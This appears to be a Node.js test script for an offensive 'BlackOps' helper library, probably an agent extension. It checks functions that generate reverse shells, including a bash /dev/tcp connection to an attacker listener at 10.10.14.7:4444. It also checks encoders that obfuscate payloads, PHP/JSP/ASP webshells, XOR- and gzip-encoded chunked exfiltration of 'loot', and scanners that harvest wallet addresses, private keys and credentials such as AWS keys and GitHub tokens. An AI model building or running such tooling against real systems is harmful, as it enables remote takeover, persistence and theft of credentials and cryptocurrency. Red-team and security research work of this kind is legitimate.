#!/usr/bin/env node
// Offline BlackOps helper checks: payloads, exfil, wallets, credential loot.
import assert from "node:assert/strict";
import zlib from "node:zlib";
import {
  buildReverseShell,
  buildWebshell,
  encodePayload,
  exfilEncode,
  scanCredentials,
  scanWallets,
  SHELL_TYPES,
} from "../config/extensions/agsot-blackops-lib.mjs";

for (const type of SHELL_TYPES) {
  const shell = buildReverseShell(type, "10.10.14.7", 4444);
  assert.ok(shell.payload.length > 10, `${type} payload is empty`);
  assert.ok(shell.listener.includes("4444"), `${type} listener is missing the port`);
}
assert.ok(buildReverseShell("bash", "10.10.14.7", 4444).payload.includes("/dev/tcp/10.10.14.7/4444"));
assert.throws(() => buildReverseShell("bash", "10.0.0.1", 70000), /port/);

const raw = buildReverseShell("bash", "10.10.14.7", 4444).payload;
for (const encoding of ["raw", "base64", "base64url", "url"]) {
  const out = encodePayload(raw, encoding, "bash");
  assert.ok(out.runner.length > 0, `${encoding} runner is empty`);
  if (encoding === "raw") assert.equal(out.runner, raw);
  if (encoding === "base64") assert.equal(Buffer.from(out.payload, "base64").toString("utf8"), raw);
  if (encoding === "base64url") assert.equal(Buffer.from(out.payload, "base64url").toString("utf8"), raw);
  if (encoding === "url") assert.equal(decodeURIComponent(out.payload), raw);
}
const ps = encodePayload("Write-Host hi", "base64", "powershell");
assert.equal(Buffer.from(ps.payload, "base64").toString("utf16le"), "Write-Host hi");

for (const kind of ["php", "jsp", "asp", "aspx"]) {
  const shell = buildWebshell(kind, "x");
  assert.ok(shell.content.includes('"x"'), `${kind} webshell missing parameter`);
  assert.ok(shell.extension.startsWith("."), `${kind} webshell missing extension`);
}
assert.throws(() => buildWebshell("jspx"), /unsupported webshell/);

const loot = "user=admin; token=abc12345";
assert.equal(Buffer.from(exfilEncode(loot, "base64").encoded, "base64").toString("utf8"), loot);
assert.equal(Buffer.from(exfilEncode(loot, "hex").encoded, "hex").toString("utf8"), loot);
assert.equal(decodeURIComponent(exfilEncode(loot, "url").encoded), loot);
assert.equal(zlib.gunzipSync(Buffer.from(exfilEncode(loot, "gzip-base64").encoded, "base64")).toString("utf8"), loot);
const xored = exfilEncode(loot, "xor-base64", { key: "k3y" });
const xbuf = Buffer.from(xored.encoded, "base64");
const key = Buffer.from("k3y");
const plain = Buffer.from(xbuf.map((b, i) => b ^ key[i % key.length])).toString("utf8");
assert.equal(plain, loot);
const chunked = exfilEncode("A".repeat(200), "base64", { chunkSize: 50 });
assert.ok(chunked.chunk_count > 1 && chunked.chunks.every((c) => c.length <= 50));

const walletText = [
  "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa",
  "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNb",
  "3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy",
  "bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh",
  "0x52908400098527886E0F7030069857D2E4169EE7",
  "So11111111111111111111111111111111111111112",
  "5HueCGU8rMjxEXxiPuD5BDku4MkFqeZyd4dZ1jvhTVqvbTLvyTJ",
].join("\n");
const wallets = scanWallets(walletText);
const byKind = (kind) => wallets.wallets.filter((w) => w.kind === kind);
assert.equal(byKind("btc-p2pkh").length, 1, "invalid BTC checksum should be skipped");
assert.equal(byKind("btc-p2sh").length, 1, "valid P2SH should be detected");
assert.equal(byKind("btc-bech32").length, 1, "valid bech32 should be detected");
assert.equal(byKind("eth").length, 1, "valid ETH should be detected");
assert.equal(byKind("solana").length, 1, "valid Solana should be detected");
assert.equal(byKind("wif").length, 1, "valid WIF should be detected");
const badBech = scanWallets("bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wla");
assert.ok(badBech.wallets.some((w) => w.kind.startsWith("btc-") && w.valid === false), "bad bech32 checksum should be reported invalid");

const creds = scanCredentials([
  "AKIAIOSFODNN7EXAMPLE",
  "ghp_ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789",
  "Authorization: Bearer abcdefghijklmnop1234",
  "https://admin:hunter2@example.com/path",
  "password=supersecret",
  "ops@example.com",
].join("\n"));
const kinds = new Set(creds.findings.map((f) => f.kind));
for (const kind of ["aws_access_key", "github_token", "bearer_token", "url_credentials", "secret_assignment", "email"]) {
  assert.ok(kinds.has(kind), `credential scan missed ${kind}`);
}
assert.equal(scanCredentials("nothing secret here").count, 0);

console.log("blackops helper tests passed: shells, encodings, webshells, exfil, wallets, credential scan");
